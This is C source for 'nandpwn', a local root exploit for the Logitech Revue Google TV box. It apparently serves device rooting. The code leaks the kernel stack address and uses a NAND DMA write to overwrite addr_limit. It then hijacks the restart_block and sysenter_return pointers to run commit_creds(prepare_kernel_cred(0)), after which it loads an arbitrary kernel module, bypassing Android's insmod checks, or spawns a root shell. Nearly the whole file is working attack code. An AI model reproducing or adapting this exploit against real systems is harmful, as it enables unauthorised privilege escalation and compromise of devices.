/*
 * nandpwn
 * Logitech Revue local root exploit
 *
 * Dan Rosenberg (dan.j.rosenberg@gmail.com)
 *
 * Fixed: IRQ clear before DMA, int 0x80 only after clobber
 */

#define _GNU_SOURCE

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <limits.h>
#include <errno.h>
#include <syscall.h>
#include <sys/mman.h>

/* Offset from base of thread_info to addr_limit variable */
#define LIMIT_OFFSET 24

/* Offset from base of thread_info to restart_block fptr */
#define RESTART_OFFSET 28

/* Logitech Revue is 50/50 user/kernel */
#define PAGE_OFFSET 0x80000000

/* Offset in vdso to sysenter return address */
#define VDSO_OFFSET 0x424

typedef int __attribute__((regparm(3))) (* _commit_creds)(unsigned long cred);
typedef unsigned long __attribute__((regparm(3))) (* _prepare_kernel_cred)(unsigned long cred);
_commit_creds commit_creds;
_prepare_kernel_cred prepare_kernel_cred;

int fds[2];

/* Forward declarations */
int fake_sys(int sys, int arg1, int arg2, int arg3);
int clobber(unsigned long addr, unsigned int pageno);
int setup(void);
unsigned long get_kstack(void);

/* simple payload */
static int __attribute__((regparm(3))) getroot()
{

	commit_creds(prepare_kernel_cred(0));
	return 0;
}

unsigned long get_kernel_addr(char *name)
{

	FILE *f;
	unsigned long addr;
	char dummy;
	char sname[512];
	int ret;

	f = fopen("/proc/kallsyms", "r");
	if (f == NULL)
		return 0;

	ret = 0;
	while(ret != EOF) {
		ret = fscanf(f, "%p %c %s\n", (void **)&addr, &dummy, sname);
		if (!strcmp(name, sname)) {
			printf("[+] %s resolved to %p\n", name, (void *)addr);
			fclose(f);
			return addr;
		}
	}

	fclose(f);
	return 0;
}

/* We need to use int 0x80 instead of sysenter because we've
 * clobbered the sysenter_return function pointer */
int fake_sys(int sys, int arg1, int arg2, int arg3)
{

	int ret;

        asm(    "movl %1, %%eax;\n"
                "movl %2, %%ebx;\n"
                "movl %3, %%ecx;\n"
                "movl %4, %%edx;\n"
                "int $0x80;\n"
                "movl %%eax, %0;\n"
                : "=r"(ret)
                : "m"(sys), "m"(arg1), "m"(arg2), "m"(arg3)
                : "eax", "ebx", "ecx", "edx");

        return ret;

}

/* Write a string using only int 0x80 (safe after clobber) */
static void safe_write(const char *s, int len)
{
	fake_sys(__NR_write, 1, (int)s, len);
}

int getprivs(unsigned long kstack, unsigned long vdso)
{

	int ret;
	unsigned long target = kstack + RESTART_OFFSET;
	unsigned long vals[9];

	memset(vals, 0, sizeof(vals));

	vals[0] = (unsigned long)&getroot;
	vals[8] = vdso;

	/* Overwrite restart_block and sysenter_return function
	 * pointers */
	int wret, rret;
	wret = fake_sys(__NR_write, fds[1], (int)&vals, 36);
	rret = fake_sys(__NR_read, fds[0], (int)target, 36);

	if (rret != 36) {
		safe_write("[D] pipe read FAILED\n", 21);
		return -1;
	}

	safe_write("[+] restart_block overwritten\n", 30);

	/* Trigger restart_syscall via int 0x80 */
	fake_sys(__NR_restart_syscall, 0, 0, 0);

	safe_write("[*] survived restart\n", 21);

	return 0;

}

int main(int argc, char * argv[])
{

	int ret, i;
	unsigned long phys, kstack, vdso;

	/* Lock all pages in RAM so demand-paging never hits NAND
	 * during the exploit. Then wait for boot activity to settle. */
	{
		int ml = mlockall(MCL_CURRENT | MCL_FUTURE);
		printf("[D] mlockall=%d e=%d\n", ml, ml < 0 ? errno : 0);
		fflush(stdout);
	}

	/* Read our entire binary to warm the page cache. mlockall
	 * likely fails (Android RLIMIT_MEMLOCK ~64K < binary size).
	 * This ensures NO demand paging from NAND during exploit. */
	{
		int exefd = open("/proc/self/exe", O_RDONLY);
		if (exefd >= 0) {
			char waste[4096];
			int nb = 0;
			while (read(exefd, waste, 4096) > 0) nb++;
			close(exefd);
			printf("[D] warmed %d pages\n", nb);
		}
		fflush(stdout);
	}
	printf("[D] sleeping 20s...\n");
	fflush(stdout);
	sleep(20);
	/* Re-warm after sleep (pages may have been evicted) */
	{
		int exefd = open("/proc/self/exe", O_RDONLY);
		if (exefd >= 0) {
			char waste[4096];
			while (read(exefd, waste, 4096) > 0) {}
			close(exefd);
		}
	}
	printf("[D] awake\n");
	fflush(stdout);

	/* Resolve kernel symbols */
	commit_creds = (_commit_creds)get_kernel_addr("commit_creds");
	fflush(stdout);
	prepare_kernel_cred = (_prepare_kernel_cred)get_kernel_addr("prepare_kernel_cred");
	fflush(stdout);

	/* Read vdso base from /proc/self/auxv (AT_SYSINFO_EHDR=33).
	 * Avoids fgets demand-paging crash from /proc/self/maps. */
	{
		int auxfd;
		unsigned long auxv[2];
		vdso = 0;

		auxfd = open("/proc/self/auxv", O_RDONLY);
		if (auxfd < 0) {
			printf("[-] Failed to open auxv.\n");
			return -1;
		}
		while (read(auxfd, auxv, 8) == 8) {
			if (auxv[0] == 33) { /* AT_SYSINFO_EHDR */
				vdso = auxv[1];
				break;
			}
			if (auxv[0] == 32) { /* AT_SYSINFO (fallback) */
				vdso = auxv[1] & ~0xFFF;
			}
			if (auxv[0] == 0) break;
		}
		close(auxfd);
	}

	if (!vdso) {
		printf("[-] Failed to resolve vdso.\n");
		return -1;
	}

	printf("[*] Resolved vdso to %lx\n", vdso);
	fflush(stdout);

	vdso += VDSO_OFFSET;

	/* Setup for our leak */
	ret = setup();

	if(ret < 0) {
		printf("[*] Setup for kstack leak failed.\n");
		return -1;
	}

	printf("[D] step: kstack leak\n"); fflush(stdout);

	/* Get our kernel stack base address using libkstack */
	kstack = get_kstack();
	printf("[*] Kernel stack found at: %lx\n", kstack);
	fflush(stdout);

	phys = kstack - PAGE_OFFSET + LIMIT_OFFSET;

	printf("[*] Clobbering physical address %lx\n", phys);
	fflush(stdout);

	/* Allocate pipe BEFORE clobber (musl functions use SYSENTER
	 * which dies after clobber corrupts sysenter_return) */
	pipe(fds);

	/* Page 0x268c is erased (all 0xFF) — confirmed by scan.
	 * addr_limit becomes 0xFFFFFFFF = full kernel access.
	 * ONE DMA only: multiple NAND controller accesses crash the box. */
	clobber(phys, 0x268c);

	/* After DMA: only int 0x80 syscalls (SYSENTER return is corrupted).
	 * Go straight to getprivs — no probing. */
	safe_write("[D] post-DMA\n", 13);

	/* Get root */
	ret = getprivs(kstack, vdso);

	/* Check uid via int 0x80 */
	int uid = fake_sys(__NR_getuid32, 0, 0, 0);

	if (uid == 0) {
		safe_write("[+] Got root!\n", 14);

		/* Dump capabilities from /proc/self/status for diagnostics */
		{
			int sfd = fake_sys(__NR_open, (int)"/proc/self/status", 0, 0);
			if (sfd >= 0) {
				char sbuf[1024];
				int sn = fake_sys(__NR_read, sfd, (int)sbuf, 1023);
				fake_sys(__NR_close, sfd, 0, 0);
				if (sn > 0) {
					sbuf[sn] = 0;
					/* Find and print Uid, Gid, Cap lines */
					int si;
					for (si = 0; si < sn; si++) {
						int match = 0;
						if (si+3 < sn) {
							if (sbuf[si] == 'C' && sbuf[si+1] == 'a' && sbuf[si+2] == 'p')
								match = 1;
							if (sbuf[si] == 'U' && sbuf[si+1] == 'i' && sbuf[si+2] == 'd')
								match = 1;
							if (sbuf[si] == 'G' && sbuf[si+1] == 'i' && sbuf[si+2] == 'd')
								match = 1;
						}
						if (match) {
							int end = si;
							while (end < sn && sbuf[end] != '\n') end++;
							if (end < sn) end++;
							safe_write(&sbuf[si], end - si);
						}
					}
				}
			}
		}

		struct { long sec; long nsec; } ts = { 2, 0 };
		fake_sys(__NR_nanosleep, (int)&ts, 0, 0);

		/* -m /path/to.ko [params]: load module via init_module(2)
		 * directly, bypassing Android's toolbox insmod which does
		 * its own userspace capability/uid checks.
		 *
		 * ramboot.ko expects files at /tmp/ramboot/ but on stock
		 * Google TV they're staged at the .ko's directory. Mirror
		 * them in-process (we have uid=0 here, execve strips it). */
		if (argc > 2 && argv[1][0] == '-' && argv[1][1] == 'm') {
			char *ko_path = argv[2];
			char *ko_params = (argc > 3) ? argv[3] : "";

			/* Derive staging dir from .ko path */
			int ko_len = 0;
			while (ko_path[ko_len]) ko_len++;
			int last_slash = -1;
			{ int k; for (k = ko_len - 1; k >= 0; k--) {
				if (ko_path[k] == '/') { last_slash = k; break; }
			}}
			int dir_len = (last_slash >= 0) ? last_slash + 1 : 0;

			/* mkdir /tmp/ramboot (0755) */
			fake_sys(__NR_mkdir, (int)"/tmp/ramboot", 0755, 0);

			/* Mirror staging files to /tmp/ramboot/ */
			{
				static char cpbuf[65536];
				static const char *fnames[] = {
					"vmlinuz", "initrd", "cmdline",
					"subarch", "ce4100.dtb", "dryrun",
					(const char *)0
				};
				int fi;
				for (fi = 0; fnames[fi]; fi++) {
					int nlen = 0;
					while (fnames[fi][nlen]) nlen++;

					/* Build source path: staging_dir + name */
					char src[256];
					int si = 0;
					{ int k; for (k = 0; k < dir_len && si < 240; k++)
						src[si++] = ko_path[k]; }
					{ int k; for (k = 0; k < nlen && si < 255; k++)
						src[si++] = fnames[fi][k]; }
					src[si] = 0;

					/* Build dest path: /tmp/ramboot/ + name */
					char dst[256];
					int di = 0;
					{ const char *p = "/tmp/ramboot/";
					  while (*p) dst[di++] = *p++; }
					{ int k; for (k = 0; k < nlen; k++)
						dst[di++] = fnames[fi][k]; }
					dst[di] = 0;

					int sfd = fake_sys(__NR_open, (int)src, 0, 0);
					if (sfd < 0) {
						safe_write("[*] skip ", 9);
						safe_write(fnames[fi], nlen);
						safe_write(" (not found)\n", 13);
						continue;
					}

					/* O_WRONLY|O_CREAT|O_TRUNC = 0x241, mode 0644 */
					int dfd = fake_sys(__NR_open, (int)dst, 0x241, 0644);
					if (dfd < 0) {
						safe_write("[-] create ", 11);
						safe_write(dst, di);
						safe_write(" failed\n", 8);
						fake_sys(__NR_close, sfd, 0, 0);
						continue;
					}

					int copied = 0, rn;
					do {
						rn = fake_sys(__NR_read, sfd,
							      (int)cpbuf, 65536);
						if (rn > 0) {
							fake_sys(__NR_write, dfd,
								 (int)cpbuf, rn);
							copied += rn;
						}
					} while (rn > 0);
					fake_sys(__NR_close, sfd, 0, 0);
					fake_sys(__NR_close, dfd, 0, 0);

					safe_write("[+] ", 4);
					safe_write(fnames[fi], nlen);
					safe_write(" -> /tmp/ramboot/ (", 19);
					{
						char nb[16]; int ni = 0, t = copied;
						if (t == 0) { nb[ni++] = '0'; }
						else {
							char tmp[16]; int ti = 0;
							while (t > 0) { tmp[ti++] = '0' + t % 10; t /= 10; }
							while (ti > 0) nb[ni++] = tmp[--ti];
						}
						safe_write(nb, ni);
					}
					safe_write(")\n", 2);
				}
			}

			char ko_buf[262144];

			safe_write("[*] loading module: ", 20);
			safe_write(ko_path, ko_len);
			safe_write("\n", 1);

			int kofd = fake_sys(__NR_open, (int)ko_path, 0, 0);
			if (kofd < 0) {
				safe_write("[-] open .ko failed\n", 20);
				fake_sys(__NR_exit, 1, 0, 0);
			}

			int total = 0, n;
			do {
				n = fake_sys(__NR_read, kofd,
					     (int)(ko_buf + total),
					     262144 - total);
				if (n > 0) total += n;
			} while (n > 0 && total < 262144);
			fake_sys(__NR_close, kofd, 0, 0);

			{
				char nb[32];
				int ni = 0, t = total;
				if (t == 0) { nb[ni++] = '0'; }
				else {
					char tmp[16]; int ti = 0;
					while (t > 0) { tmp[ti++] = '0' + t % 10; t /= 10; }
					while (ti > 0) nb[ni++] = tmp[--ti];
				}
				safe_write("[*] read ", 9);
				safe_write(nb, ni);
				safe_write(" bytes\n", 7);
			}

			int mr = fake_sys(128, (int)ko_buf, total, (int)ko_params);
			if (mr == 0) {
				safe_write("[+] module loaded\n", 18);
			} else {
				safe_write("[-] init_module = ", 18);
				char eb[16]; int ei = 0;
				int v = mr < 0 ? -mr : mr;
				if (mr < 0) { safe_write("-", 1); }
				if (v == 0) { eb[ei++] = '0'; }
				else {
					char tmp[16]; int ti = 0;
					while (v > 0) { tmp[ti++] = '0' + v % 10; v /= 10; }
					while (ti > 0) eb[ei++] = tmp[--ti];
				}
				safe_write(eb, ei);
				safe_write("\n", 1);
			}
			fake_sys(__NR_exit, mr != 0 ? 1 : 0, 0, 0);
		}

		/* exec shell via int 0x80.
		 * If argv[1] given, pass it via sh -c (musl CRT opens
		 * /dev/null on fd 0 when adb closes it before exec). */
		{
			char *sh = "/system/bin/sh";
			char *argvp[4];
			char *envp[] = { (char *)0 };
			if (argc > 1) {
				argvp[0] = sh;
				argvp[1] = "-c";
				argvp[2] = argv[1];
				argvp[3] = (char *)0;
			} else {
				argvp[0] = sh;
				argvp[1] = (char *)0;
			}
			fake_sys(__NR_execve, (int)sh, (int)argvp, (int)envp);
		}

		safe_write("[-] Failed to spawn shell\n", 26);
	}

	safe_write("[-] Failed to get root.\n", 24);
	fake_sys(__NR_exit, 1, 0, 0);

	return 1;
}
